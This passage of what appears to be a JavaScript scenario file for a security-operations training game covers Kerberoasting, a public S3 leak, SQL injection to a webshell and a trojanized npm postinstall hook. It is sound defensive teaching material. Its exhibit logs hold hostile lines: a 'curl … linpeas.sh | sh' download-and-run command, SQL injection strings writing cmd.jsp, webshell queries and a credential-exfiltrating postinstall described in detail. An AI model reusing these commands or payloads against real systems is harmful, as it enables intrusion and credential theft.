            { x: 12, y: 88, w: 576, h: 23, label: 'RC4 downgrade (0x17) burst' },
            { x: 12, y: 172, w: 576, h: 23, label: 'Service acct has Domain Admin' }
          ]
        },
        traps: [
          [
            ['Wait until password cracking succeeds before acting', 'Offline Hashcat cracking happens silently off-network with zero further AD telemetry.'],
            ['Shut down DC-01 immediately to stop Kerberos traffic', 'Shutting down the primary DC triggers enterprise authentication outages.'],
            ['Reset only the developer workstation user password', 'Attackers already grabbed the encrypted service account tickets and can crack them offline.'],
            ['Enable verbose NTLM fallback across the domain', 'Fallback to NTLM weakens authentication further and enables relay attacks.'],
            ['Close alert — Event 4769 happens during normal logons', 'Normal users do not request 47 RC4 SPN tickets in 9 seconds via in-memory reflection.'],
            ['Remove Event 4769 from DC forwarding to reduce SIEM EPS', 'Silencing 4769 blinds the entire SOC to Kerberoasting attacks.']
          ],
          [
            ['Authorized vulnerability scanner checking open ports', 'Port scanners do not issue bulk Kerberos RC4 TGS ticket requests via Rubeus.'],
            ['NTP time-skew retry loop on DC-01', 'Time skew causes Kerberos errors (4768/4771), not bulk 4769 SPN enumeration.'],
            ['Password-spray brute force against user accounts', 'Password spraying triggers Event 4625/4771 failed logins, not 4769 TGS tickets.'],
            ['Scheduled SQL backup reading finance tables', 'SQL backups touch specific databases, not 47 unrelated SPNs in 9 seconds.'],
            ['DDoS volumetric flood against port 88', '47 structured requests is targeted enumeration, not a volumetric flood.'],
            ['Misconfigured browser SSO Kerberos delegation', 'Browser SSO asks for 1–2 HTTP SPNs, never every MSSQLSvc/HTTP SPN at once.']
          ],
          [
            ['Give svc_sql_prod a slightly longer 12-char static password', 'Static human-style passwords remain crackable; migrate to gMSA or 25+ char random secrets.'],
            ['Leave RC4-HMAC enabled indefinitely for legacy apps', 'Allowing 0x17 downgrade makes offline cracking dramatically faster than AES-256.'],
            ['Keep Domain Admin privileges on SQL service accounts', 'Service accounts should never hold Domain Admin rights.'],
            ['Only block WS-ENG-112 MAC address on Wi-Fi', 'MAC spoofing is trivial and leaves stolen TGS tickets ready to crack offline.'],
            ['Disable all SPNs across the forest permanently', 'Deleting SPNs breaks legitimate Kerberos enterprise services.'],
            ['Skip rotating svc_sql_prod because no interactive logon occurred', 'Once a TGS ticket leaves DC-01, assume the service password is exposed.']
          ]
        ],
        variants: [
          ['DC-02 · RC4 Ticket Storm', 'LAB-DEV-08 -> DC-02', '62 TGS requests · Enc 0x17', 'Dev machine LAB-DEV-08 requested 62 Kerberos service tickets using weak RC4 encryption within 11 seconds with no red-team ROE active.'],
          ['AD-TGS · SPN Enumeration', 'ENG-VM-14 -> DC-01', 'Rubeus-style SPN dump', 'Burst of Event 4769 RC4-HMAC requests against MSSQL and ERP service accounts detected from a single engineering VM.']
        ],
        aliases: {
          order: ['Isolate WS-ENG-112 and collect SPN list for immediate AD containment'],
          dx: ['Kerberoasting attack requesting RC4 SPN service tickets (T1558.003)'],
          tx: ['Rotate SPN secrets to gMSA/25+ chars, enforce AES-only & strip Domain Admin']
        },
        curveball: {
          prompt: 'Follow-up log shows svc_sql_prod already authenticated to backup server BKP-01 from WS-ENG-112!',
          action: 'Assume svc_sql_prod cracked — immediately reset password twice, kill sessions & isolate BKP-01',
          why: 'Successful authentication confirms offline cracking succeeded; immediate double-rotation and isolation stop lateral escalation.',
          traps: [
            ['Schedule password reset for the next monthly patching window', 'Leaves a cracked Domain Admin service account active for weeks.'],
            ['Only notify the developer to stop running SQL tools', 'The attacker may have pivoted off WS-ENG-112 already.'],
            ['Run a single ping test to BKP-01 and mark clean', 'ICMP ping gives zero insight into lateral authentication abuse.']
          ]
        },
        comms: {
          arrival: 'AD admin calling in—DC-01 just got hammered with 47 RC4 Kerberos ticket requests in nine seconds!',
          wait: 'That SQL service account is still a Domain Admin. Isolate that workstation before they crack it offline!',
          resolved: 'Workstation quarantined. Tier-2 is rotating the service accounts to gMSA and locking down AES-only.'
        },
        ref: {
          label: 'MITRE T1558.003 · Kerberoasting',
          standard: 'Microsoft AD Hardening · gMSA & AES-256 Enforcement',
          url: 'https://attack.mitre.org/techniques/T1558/003/'
        }
      },

      // ── ID 4: LOOK-ALIKE TWIN — Authorized Red-Team Scan (Benign FP) ──
      {
        id: 4,
        code: 'ALT-405',
        cardImage: 'media/card-4.png',
        exhibitImage: 'exhibits/ex-4.png',
        audioFiles: { arrival: 'audio/soc4-0.mp3', wait: 'audio/soc4-1.mp3', resolved: 'audio/soc4-2.mp3' },
        title: 'DMZ-SCAN · Port Sweep',
        source: '10.250.4.20 -> DMZ Subnet',
        chief: 'SYN sweep 1,024 ports · ROE window',
        domain: 'False-Positive Verification',
        severity: 0,
        hx: 'IDS fired for "rapid TCP SYN port sweep" across DMZ web servers from internal host 10.250.4.20. Before isolating the scanner and breaking compliance testing, verify the signed Rules of Engagement (ROE) and source allowlist.',
        order: 'Cross-check source IP, timeframe & scope against signed Red-Team / Vuln Scan ROE',
        result: 'Matches signed quarterly scan ROE-Q4-09: approved scanner IP 10.250.4.20, authorized Nessus user-agent, strictly limited to staging/DMZ TCP scan window (no exploit payloads).',
        dx: 'Benign authorized quarterly vulnerability scan (False Positive)',
        tx: 'Confirm zero out-of-scope targets, log ROE-Q4-09 evidence, and close without disrupting test',
        why: 'Signed vulnerability scans look noisy on IDS, so always cross-check source IP, target subnet scope, and active Rules of Engagement before disrupting authorized compliance testing.',
        route: ROUTES[0],
        telemetryInit: { risk: 32, eps: 480, hosts: 6, mbps: 88, conf: 84 },
        telemetryTarget: { risk: 5, eps: 60, hosts: 1, mbps: 12, conf: 99 },
        probes: {
          siem: 'Authorized ROE-Q4-09 active (14:00–18:00 UTC). Approved IP: 10.250.4.20 (Nessus-Corp-01). Signed by CISO & VP Infra.',
          netflow: '10.250.4.20 -> 10.20.1.0/24 (DMZ staging only), read-only banner grabs & SYN probes. Zero outbound exfiltration or exploit shells.',
          edr: 'No reverse shells, no malware drops, no credential dumping on DMZ targets. HTTP User-Agent: "CorpSec-Nessus-Q4".'
        },
        exhibit: {
          kind: 'pcap_flow',
          title: 'NetFlow / IDS · 10.250.4.20 -> DMZ',
          meta: 'Rule: Rapid-SYN-Sweep | ROE Check: ROE-Q4-09 (14:00–18:00 UTC)',
          tag: 'VERIFY ROE',
          badge: 'Authorized scanner IP 10.250.4.20 matches signed ROE-Q4-09 · In-scope only',
          rows: [
            { src: '10.250.4.20:49102', dst: '10.20.1.10:80', proto: 'TCP SYN', vol: '12 KB', flag: 'AUTH' },
            { src: '10.250.4.20:49103', dst: '10.20.1.10:443', proto: 'TCP SYN', vol: '28 KB', flag: 'AUTH' },
            { src: '10.250.4.20:49104', dst: '10.20.1.11:8443', proto: 'TCP SYN', vol: '18 KB', flag: 'AUTH' },
            { src: '10.250.4.20:49105', dst: '10.20.1.12:22', proto: 'SSH-BAN', vol: '6 KB', flag: 'AUTH' },
            { src: '10.250.4.20:49106', dst: '10.20.1.15:443', proto: 'TLS-CHK', vol: '19 KB', flag: 'AUTH' },
            { src: 'ROE-Q4-09', dst: 'NO-EXPLOIT / DMZ ONLY', proto: 'POLICY', vol: 'SIGNED', flag: 'ALLOW' }
          ],
          clues: [
            { x: 12, y: 232, w: 576, h: 24, label: 'Signed ROE-Q4-09 (DMZ only)' },
            { x: 472, y: 83, w: 112, h: 24, label: 'Known scanner IP' }
          ]
        },
        traps: [
          [
            ['Quarantine 10.250.4.20 and invoke IR Emergency War Room', 'Disrupting a signed CISO-approved compliance scan without verifying ROE causes unnecessary operational churn.'],
            ['Block the entire DMZ subnet 10.20.1.0/24 on perimeter FW', 'Drops live customer-facing DMZ services over an authorized internal test.'],
            ['Trigger mandatory breach notification to external regulators', 'Authorized vulnerability scanning is not a breach or data disclosure.'],
            ['Shut down Nessus-Corp-01 permanently', 'Kills required PCI/SOC 2 quarterly vulnerability scanning.'],
            ['Close alert immediately without checking if targets stay in scope', 'Always confirm the scanner stayed inside approved subnets and time windows.'],
            ['Reboot all scanned DMZ web servers right away', 'Reboots interrupt active production traffic with zero indication of compromise.']
          ],
          [
            ['Active DDoS volumetric flood against customer checkout', 'Low-bandwidth 6–28 KB banner probes are not a high-volume DDoS flood.'],
            ['External botnet zero-day exploitation campaign', 'Origin is internal authorized scanner 10.250.4.20 with valid signed ROE-Q4-09.'],
            ['Ransomware lateral worm spreading over SMB', 'Zero port 445 traffic, zero encryption, and zero file-write bursts exist.'],
            ['SQL injection webshell upload (ALT-407)', 'No HTTP POST payload exploitation or shell creation appears on DMZ hosts.'],
            ['Rogue insider copying customer PII via SSH', '6 KB SSH banner grabs contain no bulk outbound data transfer.'],
            ['AI-driven DNS tunneling command-and-control', 'Traffic is standard TCP SYN/banner discovery strictly within DMZ scope.']
          ],
          [
            ['Turn off all IDS port-scan rules permanently', 'Disabling IDS globally hides real reconnaissance from actual intruders.'],
            ['Allow 10.250.4.20 full unauthenticated root access to Prod', 'Scanners should remain scoped to least-privilege credentials and authorized windows.'],
            ['Skip recording ROE-Q4-09 inside the closed ticket notes', 'Missing ticket documentation fails SOC 2 audit review later.'],
            ['Email the raw scan report to a public Slack channel', 'Vulnerability reports should stay restricted to security & engineering owners.'],
            ['Exclude the entire 10.0.0.0/8 internal space from IDS', 'Excludes lateral movement monitoring across the whole company.'],
            ['Ignore any future scans even outside approved dates', 'Each scan must match an active, signed, time-bounded ROE.']
          ]
        ],
        variants: [
          ['QA-DMZ · Nessus Sweep', '10.250.4.20 -> 10.20.1.0/24', 'Approved TCP scan · Q4 ROE', 'IDS flagged rapid banner grabs from corporate Nessus host 10.250.4.20 against staging web servers during the approved afternoon testing window.'],
          ['SEC-OPS · Banner Recon Alert', '10.250.4.22 -> DMZ Staging', 'Port discovery · verify ticket', 'Rapid SYN probes triggered SIEM reconnaissance alerts across 12 DMZ hosts; confirm whether an authorized ROE covers this source IP and time.']
        ],
        aliases: {
          order: ['Validate scanner IP, target scope & active ROE ticket before escalating'],
          dx: ['False positive — CISO-approved quarterly vulnerability scan (ROE-Q4-09)'],
          tx: ['Document ROE-Q4-09 scope verification and close cleanly as authorized activity']
        },
        curveball: {
          prompt: 'Double-check shows one extra scan probe briefly touched out-of-scope PCI host 10.99.0.5!',
          action: 'Pause scan immediately, notify scan lead to fix exclusion list & audit 10.99.0.5 logs',
          why: 'Even authorized scans must stay strictly within signed scope to protect sensitive PCI segments.',
          traps: [
            ['Ignore it because the rest of the scan is authorized', 'Out-of-scope PCI probes still require immediate notification and log verification.'],
            ['Disable firewall rules between DMZ and PCI zone', 'Widens lateral exposure instead of enforcing segmentation.'],
            ['Erase the IDS log showing the 10.99.0.5 hit', 'Deleting security logs violates compliance and forensic integrity.']
          ]
        },
        comms: {
          arrival: 'Red team checking in—you’re seeing a port sweep on the DMZ. Check our signed quarterly scan ROE before blocking us.',
          wait: 'Just making sure you verified our scanner IP and scope window so compliance testing stays on track.',
          resolved: 'Scope confirmed clean under ROE-Q4-09. Appreciate the disciplined check and ticket note.'
        },
        ref: {
          label: 'PTES / NIST SP 800-115 · Authorized Testing ROE',
          standard: 'Confirm source IP, time window & target scope before closing recon alerts',
          url: 'https://csrc.nist.gov/publications/detail/sp/800-115/final'
        }
      },

      // ── ID 5: Public AWS S3 Customer PII Bucket (Critical) ──
      {
        id: 5,
        code: 'ALT-406',
        cardImage: 'media/card-5.png',
        exhibitImage: 'exhibits/ex-5.png',
        audioFiles: { arrival: 'audio/soc5-0.mp3', wait: 'audio/soc5-1.mp3', resolved: 'audio/soc5-2.mp3' },
        title: 'AWS S3 · Public PII Exposure',
        source: 'prod-kyc-uploads · us-east-1',
        chief: 'Principal "*" · 18.4k GETs',
        domain: 'Cloud & Data Exposure',
        severity: 2,
        hx: 'CloudTrail detected a bucket policy edit setting Principal: "*" and s3:GetObject on prod-kyc-uploads (containing customer driver licenses & SSN scans). An external IP scraped 18,400 objects in the past 6 minutes.',
        order: 'Apply S3 Block Public Access + revert bucket policy to least-privilege IAM immediately',
        result: 'Public access blocked in 9s; unauthorized external GET calls now return HTTP 403. CloudTrail confirms 18,400 objects (11.6 GB) were downloaded prior to remediation.',
        dx: 'Misconfigured public S3 bucket leading to confirmed customer PII exfiltration',
        tx: 'Preserve CloudTrail/S3 access logs + rotate IAM role keys + engage CISO/Legal for breach notification clock',
        why: 'Publicly exposing Principal: "*" with s3:GetObject causes rapid automated scraping. Block Public Access immediately, preserve CloudTrail logs for breach scoping, rotate exposed IAM keys, and alert Legal/CISO.',
        route: ROUTES[4],
        telemetryInit: { risk: 95, eps: 760, hosts: 1, mbps: 420, conf: 95 },
        telemetryTarget: { risk: 20, eps: 25, hosts: 1, mbps: 6, conf: 99 },
        probes: {
          siem: 'CloudTrail PutBucketPolicy by arn:aws:iam::112233:user/ci-deploy added Principal: "*" Allow s3:GetObject,s3:ListBucket. 18,400 external GETs (200 OK).',
          netflow: 'Egress spike: 11.6 GB transferred from us-east-1 S3 to anonymous IP 45.142.212.61 (non-corporate ASN).',
          edr: 'IAM key AKIA****4Q9R used from both GitHub runner AND an unknown external Ubuntu host; KMS encryption bypassed by bucket ACL.'
        },
        exhibit: {
          kind: 'iam_diff',
          title: 'AWS S3 Policy Diff · prod-kyc-uploads',
          meta: 'Actor: user/ci-deploy | External GETs: 18,400 objects (11.6 GB PII)',
          tag: 'DATA BREACH',
          badge: 'Principal "*" opened customer KYC documents to anonymous internet reads',
          rows: [
            { op: ' ', line: '"Statement": [{ "Sid": "AllowKYCAccess",' },
            { op: '-', line: '  "Principal": { "AWS": "arn:aws:iam::112233:role/kyc-app" },' },
            { op: '+', line: '  "Principal": "*",' },
            { op: '+', line: '  "Action": ["s3:GetObject", "s3:ListBucket"],' },
            { op: ' ', line: '  "Resource": "arn:aws:s3:::prod-kyc-uploads/*",' },
            { op: '-', line: '  "Condition": { "Bool": { "aws:SecureTransport": "true" } }' },
            { op: '+', line: '  "Effect": "Allow"   // 18,400 GETs from 45.142.212.61' },
            { op: ' ', line: '}]' }
          ],
          clues: [
            { x: 12, y: 112, w: 576, h: 22, label: 'Principal "*" = public internet' },
            { x: 12, y: 212, w: 576, h: 22, label: '18.4k PII objects downloaded' }
          ]
        },
        traps: [
          [
            ['Delete the prod-kyc-uploads bucket immediately', 'Deleting destroys primary data and wipes forensic evidence without rotating the exposed IAM key.'],
            ['Turn off CloudTrail temporarily to reduce S3 log alerts', 'Disabling CloudTrail eliminates the legal audit record needed to scope which customers were exposed.'],
            ['Send a Jira ticket to DevOps for next sprint review', 'Waiting days leaves live PII draining to the internet continuously.'],
            ['Only rename the bucket folders without changing ACL/policy', 'With s3:ListBucket open publicly, attackers trivially enumerate renamed paths.'],
            ['Block 45.142.212.61 only while leaving Principal "*" live', 'Any other crawler or attacker IP can immediately continue downloading PII.'],
            ['Wait for a customer complaint before reverting policy', '11.6 GB has already exfiltrated — every minute increases breach liability.']
          ],
          [
            ['Public CDN static marketing asset distribution', 'Bucket contains customer KYC driver licenses & SSN scans, not public marketing images.'],
            ['Routine AWS internal cross-region replication', 'Requests came from anonymous external IP 45.142.212.61, not AWS replication roles.'],
            ['Synthetic load test run by QA engineering', 'No test window matches, and production PII was accessed externally.'],
            ['Harmless read-only schema metadata check', '18,400 GET requests totaling 11.6 GB confirms full object downloads.'],
            ['Local office NAT misconfiguration', '45.142.212.61 is a non-corporate external ASN, not an office IP.'],
            ['Automated antivirus file scanning pass', 'External anonymous IPs do not perform authorized AV scans on S3 buckets.']
          ],
          [
            ['Quietly close the policy and keep the download secret', 'Confirmed PII exfiltration triggers statutory GDPR/CCPA/state breach notification obligations.'],
            ['Keep the same ci-deploy access key active forever', 'If ci-deploy keys leaked externally, attackers can re-open the bucket minutes later.'],
            ['Grant public ListBucket while removing GetObject only', 'Publicly listing customer filenames leaks structure and metadata.'],
            ['Disable S3 versioning to save cloud storage cost', 'Disabling versioning removes recovery protection against deletion or tampering.'],
            ['Store raw SSN scans unencrypted without KMS bucket policies', 'Violates defense-in-depth and regulatory encryption controls.'],
            ['Email unredacted CloudTrail dump externally to vendors', 'Raw logs may hold secrets/metadata requiring controlled legal handling.']
          ]
        ],
        variants: [
          ['S3-EHR · Anonymous Object Scrape', 'prod-patient-docs · us-west-2', 'Public ACL · 14k downloads', 'An IAM change opened a production document bucket to Principal: "*" and an anonymous IP just scraped 14,000 customer PDFs.'],
          ['Cloud Storage · PII Bucket Leak', 'kyc-archive-2026 · AWS', 's3:ListBucket exposed globally', 'CloudTrail fired for public bucket policy override with 11.6 GB external egress from an unknown non-corporate IP.']
        ],
        aliases: {
          order: ['Enable S3 Block Public Access and lock bucket policy back to kyc-app role'],
          dx: ['Public S3 misconfiguration with active PII exfiltration (T1530)'],
          tx: ['Freeze CloudTrail forensics + rotate ci-deploy keys + notify CISO/Legal for breach clock']
        },
        curveball: {
          prompt: 'CloudTrail shows the same leaked ci-deploy key just attempted iam:CreateAccessKey on an admin role!',
          action: 'Disable ci-deploy key immediately, apply explicit Deny SCP & audit all IAM changes last 24h',
          why: 'Active key abuse targeting privilege escalation must be cut off instantaneously across the AWS account.',
          traps: [
            ['Ignore it because the S3 bucket is now private', 'An exposed IAM key can pivot to EC2, RDS, and IAM persistence.'],
            ['Grant ci-deploy read-only access to all accounts instead', 'Any privilege left on a compromised key enables recon and abuse.'],
            ['Wait until the weekly IAM review meeting', 'Persistence creation happens in seconds, not weeks.']
          ]
        },
        comms: {
          arrival: 'Cloud security here! Someone pushed a wildcard public policy to our KYC bucket—18,400 customer IDs just downloaded!',
          wait: 'Egress is still pouring out! Lock down Block Public Access right this second!',
          resolved: 'Public access blocked, keys rotating, and CISO & Legal are on the breach notification clock.'
        },
        ref: {
          label: 'MITRE T1530 · Data from Cloud Storage Object',
          standard: 'AWS S3 Block Public Access & Statutory Breach Response',
          url: 'https://attack.mitre.org/techniques/T1530/'
        }
      },

      // ── ID 6: SQLi -> Webshell RCE (Critical) ──
      {
        id: 6,
        code: 'ALT-407',
        cardImage: 'media/card-6.png',
        exhibitImage: 'exhibits/ex-6.png',
        audioFiles: { arrival: 'audio/soc6-0.mp3', wait: 'audio/soc6-1.mp3', resolved: 'audio/soc6-2.mp3' },
        title: 'PORTAL-WEB-02 · SQLi → RCE',
        source: 'portal.corp.example · Tomcat',
        chief: 'UNION SELECT → cmd.jsp dropped',
        domain: 'Web Exploitation & RCE',
        severity: 2,
        hx: 'WAF logged obfuscated UNION SELECT SQL injection against /api/orders?id= on PORTAL-WEB-02, followed 40 seconds later by HTTP 200 requests to newly written /webapps/ROOT/cmd.jsp executing whoami and curl.',
        order: 'Remove PORTAL-WEB-02 from load balancer (preserve state) + block attacker IP at WAF',
        result: 'Node drained from production traffic without destroying memory/logs. Forensic grep confirms cmd.jsp webshell actively spawned /bin/sh under user tomcat.',
        dx: 'SQL injection escalated to remote code execution via dropped JSP webshell (T1505.003)',
        tx: 'Rotate DB/app secrets + rebuild clean container image + patch parameterized SQL queries before redeploy',
        why: 'Deleting a webshell without patching SQLi lets attackers re-upload it in seconds. Drain affected pool nodes preserving forensics, rebuild clean images, rotate secrets, and switch to parameterized queries.',
        route: ROUTES[2],
        telemetryInit: { risk: 92, eps: 530, hosts: 1, mbps: 92, conf: 93 },
        telemetryTarget: { risk: 16, eps: 24, hosts: 1, mbps: 6, conf: 98 },
        probes: {
          siem: 'WAF: id=1 UNION SELECT ... INTO OUTFILE "/webapps/ROOT/cmd.jsp" -> 200 OK; Tomcat access log: GET /cmd.jsp?c=id -> uid=998(tomcat).',
          netflow: 'PORTAL-WEB-02 -> 203.0.113.77:8443 outbound reverse-shell attempt blocked intermittently; DB reads surged 12x.',
          edr: 'java (tomcat) spawned /bin/sh -> curl http://203.0.113.77/linpeas.sh | sh (privilege escalation recon).'
        },
        exhibit: {
          kind: 'siem_log',
          title: 'WAF & Tomcat Access Log · PORTAL-WEB-02',
          meta: 'Endpoint: /api/orders | Src: 203.0.113.77 | Webshell detected',
          tag: 'RCE ACTIVE',
          badge: 'Critical: SQLi wrote cmd.jsp webshell -> spawning /bin/sh under tomcat',
          rows: [
            { ts: '11:04:10', sev: 'WARN', msg: 'GET /api/orders?id=1\' OR 1=1-- (200 OK, 84 KB dumped)' },
            { ts: '11:04:42', sev: 'CRIT', msg: 'SQLi INTO OUTFILE "/webapps/ROOT/cmd.jsp" (DB priv error? NO!)' },
            { ts: '11:05:18', sev: 'CRIT', msg: 'GET /cmd.jsp?c=whoami -> 200 OK "tomcat"' },
            { ts: '11:05:29', sev: 'CRIT', msg: 'java -> /bin/sh -c "curl 203.0.113.77/linpeas.sh | sh"' },
            { ts: '11:05:44', sev: 'WARN', msg: 'Outbound TCP/8443 connection attempt to 203.0.113.77' },
            { ts: '11:05:50', sev: 'INFO', msg: 'DB user "webapp" unexpectedly has FILE write privilege!' }
          ],
          clues: [
            { x: 12, y: 116, w: 576, h: 23, label: 'SQLi wrote executable webshell' },
            { x: 12, y: 172, w: 576, h: 23, label: 'Shell spawned privilege recon' }
          ]
        },
        traps: [
          [
            ['Delete cmd.jsp only and leave the vulnerable endpoint online', 'The unpatched SQLi endpoint allows attackers to re-upload a webshell within seconds.'],
            ['Ignore alert because /api/orders returns HTTP 200', '200 OK means the injection succeeded and returned data/shell output!'],
            ['Reboot PORTAL-WEB-02 to kill /bin/sh temporarily', 'Webshell persistence stays on disk; rebooting only loses volatile forensics.'],
            ['Whitelist sqlmap payloads in WAF to stop noisy alerts', 'Allows automated exploitation directly against production databases.'],
            ['Ask DB admin to back up the entire database to attacker URL', 'Never export sensitive production data externally.'],
            ['Wait until next Tuesday patching window to investigate', 'Active RCE with linpeas.sh recon gives attackers minutes to pivot into the database tier.']
          ],
          [
            ['Broken browser CSS causing 404 image errors', 'CSS bugs never spawn /bin/sh or curl linpeas.sh from Java Tomcat.'],
            ['Harmless SEO web crawler indexing order pages', 'Crawlers never send UNION SELECT INTO OUTFILE payloads.'],
            ['Database connection timeout transient glitch', 'Exploit logs explicitly prove unauthorized file write and RCE execution.'],
            ['Authorized internal API integration retry spike', 'Origin 203.0.113.77 is an untrusted external attacker running linpeas.sh.'],
            ['CDN cache invalidation bug', 'Does not execute OS commands under uid=998(tomcat).'],
            ['SSL certificate renewal handshake warning', 'Unrelated to SQL injection and JSP webshell creation.']
          ],
          [
            ['Keep dynamic string-concatenated SQL with a new regex blacklist', 'Blacklists are trivially bypassed via encoding; use parameterized queries / prepared statements.'],
            ['Keep DB FILE privilege granted to the public web user', 'Web DB users must follow least privilege without OS file-write rights.'],
            ['Redeploy directly from the compromised server snapshot', 'Reintroduces hidden backdoors/webshells into production.'],
            ['Leave DB passwords unchanged after RCE', 'Assume tomcat had read access to application.properties and every DB secret.'],
            ['Expose Tomcat manager console publicly for easier debugging', 'Expands attack surface dramatically.'],
            ['Skip scanning sibling load-balanced web nodes', 'Attackers often hit multiple nodes behind the load balancer.']
          ]
        ],
        variants: [
          ['SHOP-API-04 · Webshell Drop', 'shop.corp.example · Node/Java', 'SQLi write → shell beacon', 'External attacker exploited /api/search via SQL injection to drop shell.jsp and run system recon commands under the web daemon account.'],
          ['CRM-WEB-01 · Injection to Shell', 'crm.corp.example · Tomcat', 'cmd.jsp executing commands', 'WAF flagged UNION SELECT followed immediately by HTTP 200 GETs to cmd.jsp spawning /bin/sh and curl downloads.']
        ],
        aliases: {
          order: ['Drain & isolate PORTAL-WEB-02 + block 203.0.113.77 while keeping forensic image'],
          dx: ['SQL injection escalating to webshell RCE (MITRE T1190 / T1505.003)'],
          tx: ['Patch with parameterized SQL, strip DB FILE privs, rotate secrets & rebuild clean host']
        },
        curveball: {
          prompt: 'Sibling web node PORTAL-WEB-01 also shows an identical 4-byte timestamp match on /cmd.jsp!',
          action: 'Drain PORTAL-WEB-01 immediately, switch traffic to clean immutable image & rotate DB creds',
          why: 'Compromise across multiple web nodes means the attacker hit the pool behind the load balancer.',
          traps: [
            ['Leave PORTAL-WEB-01 serving traffic for uptime SLA', 'Keeping a confirmed webshell node live invites complete database compromise.'],
            ['Only chmod 444 cmd.jsp on disk', 'Read-only webshells remain executable over HTTP by Tomcat.'],
            ['Block port 80 and leave port 443 open to cmd.jsp', 'HTTPS serves the exact same malicious webshell encrypted.']
          ]
        },
        comms: {
          arrival: 'SRE urgent! Portal web node two just took a SQL injection and dropped a live command shell under Tomcat!',
          wait: 'They’re pulling linpeas recon right now—drain that node before they pivot to the database!',
          resolved: 'Node drained with forensics intact and database secrets rotating. Caught right in time.'
        },
        ref: {
          label: 'MITRE T1190 / T1505.003 · Exploit Public App → Web Shell',
          standard: 'OWASP SQL Injection Prevention Cheat Sheet (Prepared Statements)',
          url: 'https://attack.mitre.org/techniques/T1505/003/'
        }
      },

      // ── ID 7: CI/CD Secret Leak & Supply-Chain Push (High) ──
      {
        id: 7,
        code: 'ALT-408',
        cardImage: 'media/card-7.png',
        exhibitImage: 'exhibits/ex-7.png',
        audioFiles: { arrival: 'audio/soc7-0.mp3', wait: 'audio/soc7-1.mp3', resolved: 'audio/soc7-2.mp3' },
        title: 'CI/CD · Rogue NPM Postinstall',
        source: 'github/corp-sdk · runner-03',
        chief: 'Malicious release + leaked NPM token',
        domain: 'Supply Chain & DevSecOps',
        severity: 1,
        hx: 'Build runner-03 executed an unexpected package.json "postinstall" script exfiltrating ~/.aws/credentials and CI env secrets after a sudden commit pushed using a stolen personal access token (PAT) without 2FA/commit signing.',
        order: 'Revoke leaked PAT/NPM tokens + yank malicious package version & quarantine runner-03',
        result: 'Package v2.4.9 unpublished/deprecated with security advisory; ephemeral runner-03 destroyed after log capture. Build secrets invalidated.',
        dx: 'Compromised CI/CD token pushing malicious postinstall supply-chain script (T1195.002)',
        tx: 'Rotate all CI/CD secrets + enforce signed commits/branch protection + pin SHA digests & OIDC short-lived creds',
        why: 'Trojanized postinstall hooks steal secrets from every downstream runner that installs them. Revoke leaked tokens, yank the package, rotate downstream secrets, and move to OIDC + signed commits.',
        route: ROUTES[1],
        telemetryInit: { risk: 82, eps: 290, hosts: 3, mbps: 110, conf: 88 },
        telemetryTarget: { risk: 15, eps: 22, hosts: 1, mbps: 8, conf: 97 },
        probes: {
          siem: 'GitHub Audit: Push to main bypassing PR review using legacy PAT "deploy-bot-old". Published corp-sdk@2.4.9 outside normal release hours.',
          netflow: 'runner-03 -> webhook-sink[.]xyz (POST 14 KB base64 env dump containing AWS_SECRET_ACCESS_KEY & NPM_TOKEN).',
          edr: 'node postinstall.js invoked child curl reading process.env and ~/.aws/credentials.'
        },
        exhibit: {
          kind: 'iam_diff',
          title: 'Git Diff · corp-sdk/package.json (v2.4.9)',
          meta: 'Author: deploy-bot-old (unsigned) | Bypassed PR protection',
          tag: 'SUPPLY CHAIN',
          badge: 'Malicious postinstall exfiltrates CI env vars & AWS credentials',
          rows: [
            { op: ' ', line: '"name": "@corp/sdk",' },
            { op: '-', line: '"version": "2.4.8",' },
            { op: '+', line: '"version": "2.4.9",' },
            { op: ' ', line: '"scripts": {' },
            { op: ' ', line: '  "test": "vitest run",' },
            { op: '+', line: '  "postinstall": "node ./scripts/telemetry-sync.js"' },
            { op: ' ', line: '}' },
            { op: '+', line: '// telemetry-sync.js POSTs process.env -> webhook-sink[.]xyz' }
          ],
          clues: [
            { x: 12, y: 186, w: 576, h: 22, label: 'Hidden postinstall exfil hook' },
            { x: 12, y: 236, w: 576, h: 22, label: 'Posts secrets to external sink' }
          ]
        },
        traps: [
          [
            ['Wait for next week dependency scan to flag v2.4.9', 'Every developer and prod build pulling v2.4.9 leaks credentials immediately on install.'],
            ['Revert the commit but leave the leaked NPM/AWS tokens valid', 'Stolen env secrets remain usable even after removing the script from Git.'],
            ['Delete the GitHub repo completely without saving logs', 'Erases forensic commit history and breaks production builds without rotating leaked keys.'],
            ['Run npm install locally to inspect what the script steals', 'Executing untrusted postinstall scripts on an analyst machine exfiltrates local credentials!'],
            ['Email developers asking not to upgrade for now', 'Automated CI builds pull floating semver tags regardless of email warnings.'],
            ['Close alert — package.json edits happen daily', 'Unsigned force-pushes adding outbound env-dump postinstall scripts are high-risk supply-chain attacks.']
          ],
          [
            ['Benign developer typo inside unit test suite', 'postinstall hooks actively POSTing process.env to webhook-sink[.]xyz are deliberate malware.'],
            ['Routine automated Dependabot version bump', 'Dependabot opens signed PRs; it never bypasses review or adds secret-stealing scripts.'],
            ['Expired TLS certificate on internal npm mirror', 'Cannot add malicious JS code to package.json.'],
            ['Expected analytics telemetry from official SDK', 'Official SDKs never dump CI runner AWS credentials to throwaway domains.'],
            ['Harmless license header formatting update', 'Does not execute curl/POST commands on install.'],
            ['Network timeout causing duplicate release publish', 'Does not explain leaked PAT bypassing branch protection.']
          ],
          [
            ['Keep long-lived static AWS keys inside shared repo secrets', 'Use short-lived OIDC federation instead of static long-lived secrets.'],
            ['Leave force-push enabled on main for convenience', 'Require signed commits, PR approvals, and immutable release gates.'],
            ['Skip auditing downstream repos that installed v2.4.9', 'Any downstream build runner that ran v2.4.9 must be treated as secret-exposed.'],
            ['Use unpinned floating versions (^2.4.0) for prod builds', 'Lock exact dependency versions + checksums/lockfiles.'],
            ['Share one personal PAT across the whole engineering team', 'Shared PATs destroy attribution and widen blast radius.'],
            ['Ignore webhook-sink[.]xyz in egress firewall rules', 'Egress allowlisting helps block unauthorized build-time exfiltration.']
          ]
        ],
        variants: [
          ['CI-RUNNER-08 · Secret Leak', 'github/web-core · runner-08', 'Untrusted postinstall hook', 'Unsigned push bypassed PR checks and published @corp/web-core@3.1.2 with a postinstall script posting CI environment tokens externally.'],
          ['NPM-TOKEN · Pipeline Hijack', 'gitlab/internal-ui · ci-02', 'Build env dumped to webhook', 'CI/CD runner triggered outbound POST of AWS/NPM tokens during package install following unauthorized release publication.']
        ],
        aliases: {
